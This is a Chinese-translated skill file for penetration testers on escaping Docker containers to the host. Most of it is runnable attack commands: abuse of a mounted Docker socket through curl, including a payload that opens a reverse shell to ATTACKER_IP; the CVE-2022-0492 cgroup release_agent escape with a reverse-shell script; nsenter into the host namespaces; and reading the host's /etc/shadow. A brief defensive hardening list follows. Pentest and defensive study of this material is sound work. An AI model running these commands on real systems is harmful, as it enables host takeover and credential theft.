---
name: docker-container-escape
title: Docker 容器逃逸
description: 利用容器配置错误、挂载的 socket、特权模式、能力滥用与内核漏洞，从 Docker 容器逃逸到宿主系统。在渗透测试期间测试容器化环境的突破漏洞时使用本技能。涵盖 Docker socket 挂载、cgroup 逃逸、nsenter 技术与 Kubernetes Pod 逃逸。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [docker, container-escape, container-security, kubernetes, privileged-container, pentest, breakout]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/docker-container-escape/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Docker 容器逃逸

## 使用场景
- 在渗透测试期间获得 Docker 容器内 shell 访问权限时
- 在测试 Kubernetes Pod 的突破漏洞时
- 在评估容器安全配置时
- 在测试从容器到宿主机的权限提升时


## 前置条件
- 目标系统上的 shell 访问权限（普通用户或受限权限）
- 适用于目标操作系统的枚举工具（LinPEAS、WinPEAS 等）
- 理解目标操作系统的权限模型与常见配置错误
- 能够在目标上传输文件或编译工具

## 工作流程

### 阶段 1：容器检测与枚举

```bash
# 我是否在容器中？
cat /proc/1/cgroup 2>/dev/null | grep -i docker
ls -la /.dockerenv
hostname  # 容器 ID 看起来像十六进制字符串：a1b2c3d4e5f6

# 自动化检测
# amicontained — 容器内省工具
./amicontained

# DeepCE — Docker 权限提升扫描器
./deepce.sh

# 检查是否挂载了 Docker socket（严重发现）
ls -la /var/run/docker.sock
ls -la /run/docker.sock

# 检查能力
capsh --print
cat /proc/self/status | grep Cap

# 检查是否为特权模式
cat /proc/self/status | grep -i "seccomp\|cap"
# 如果 CapEff: 0000003fffffffff → 特权容器！

# 检查挂载的卷
mount | grep -v "proc\|sys\|dev\|overlay"
df -h
cat /proc/mounts
```

### 阶段 2：Docker Socket 逃逸（最常见）

```bash
# 如果 /var/run/docker.sock 被挂载 — 游戏结束
# 你可以创建一个新的特权容器，并挂载宿主机文件系统

# 方法 1：在容器内使用 Docker 客户端
# 安装 Docker CLI 或使用 curl 调用 API
docker -H unix:///var/run/docker.sock run -it --rm --privileged \
  -v /:/hostfs alpine:latest chroot /hostfs bash

# 方法 2：使用 curl（当 Docker CLI 不可用时）
# 列出运行中的容器
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | jq

# 创建具有宿主机访问权限的特权容器
curl -s --unix-socket /var/run/docker.sock -X POST \
  -H "Content-Type: application/json" \
  http://localhost/containers/create \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh", "-c", "chroot /hostfs /bin/bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\""],
    "HostConfig": {
      "Binds": ["/:/hostfs"],
      "Privileged": true
    }
  }'

# 启动容器
curl -s --unix-socket /var/run/docker.sock -X POST \
  http://localhost/containers/CONTAINER_ID/start
```

### 阶段 3：特权容器逃逸

```bash
# 如果容器以 --privileged 模式运行：

# 方法 1：挂载宿主机文件系统
mkdir /tmp/hostfs
mount /dev/sda1 /tmp/hostfs
ls /tmp/hostfs/  # 你现在拥有宿主机文件系统访问权限！
chroot /tmp/hostfs bash

# 方法 2：cgroup 逃逸（CVE-2022-0492）
# 创建一个 release_agent 指向宿主机的 cgroup
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p $d/escape
echo 1 > $d/escape/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > $d/release_agent
echo '#!/bin/sh' > /cmd
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /cmd
chmod +x /cmd
sh -c "echo \$\$ > $d/escape/cgroup.procs"

# 方法 3：nsenter 进入宿主机 PID 命名空间
nsenter -t 1 -m -u -i -n -p -- /bin/bash
# 需要：CAP_SYS_ADMIN 或 --pid=host
```

### 阶段 4：基于能力的逃逸

```bash
# CAP_SYS_ADMIN — 用途最广的能力
# 允许挂载、cgroup 操纵等
# 使用上面的 cgroup 逃逸方法

# CAP_SYS_PTRACE — 进程跟踪
# 注入到从容器可见的宿主机进程
# 在设置了 --pid=host 时有效

# CAP_NET_ADMIN — 网络操纵
# ARP 欺骗、路由操纵
# 转向攻击宿主机网络服务

# CAP_DAC_READ_SEARCH — 读取任意文件
# 通过 /proc/1/root/ 读取宿主机文件
cat /proc/1/root/etc/passwd
cat /proc/1/root/etc/shadow
```

## 🔵 蓝队检测
- **绝不将 Docker socket** 挂载进容器
- **绝不使用 --privileged**，除非绝对必要
- **丢弃所有能力**：`--cap-drop=ALL --cap-add=ONLY_NEEDED`
- **使用无根容器**：以非 root 身份运行 Docker 守护进程
- **Seccomp 配置**：应用严格的 seccomp 配置
- **AppArmor/SELinux**：对容器强制执行 MAC 策略
- **只读根文件系统**：`--read-only` 标志

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Docker socket | Docker API 的 Unix socket — 挂载它就等于获得完整的 Docker 控制权 |
| 特权模式 | 拥有全部能力且无 seccomp 的容器 — 实质上等同于宿主机上的 root |
| cgroup 逃逸 | 利用 Linux cgroups 的 release_agent 机制在宿主机上执行命令 |
| nsenter | 进入另一个进程的命名空间（例如宿主机上的 PID 1） |
| 能力（Capability） | 细粒度的 Linux 权限 — 某些能力可促成容器逃逸 |

## 输出格式
```
容器逃逸报告
========================
容器：web-app-prod（Docker 20.10.21）
逃逸方式：容器内挂载了 Docker socket
影响：宿主机系统完全失陷

证据：
  $ ls -la /var/run/docker.sock
  srw-rw---- 1 root docker 0 /var/run/docker.sock
  
  $ docker -H unix:///var/run/docker.sock run --privileged -v /:/hostfs alpine cat /hostfs/etc/shadow
  root:$6$hash:19000:0:99999:7:::

修复建议：
1. 从容器配置中移除 Docker socket 挂载
2. 使用无根 Docker 模式
3. 应用 seccomp 与 AppArmor 配置
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- HackTricks：[Docker Breakout](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation)
- Docker：[Security Best Practices](https://docs.docker.com/engine/security/)
- DeepCE：[Container Escape Scanner](https://github.com/stealthcopter/deepce)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/docker-container-escape/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
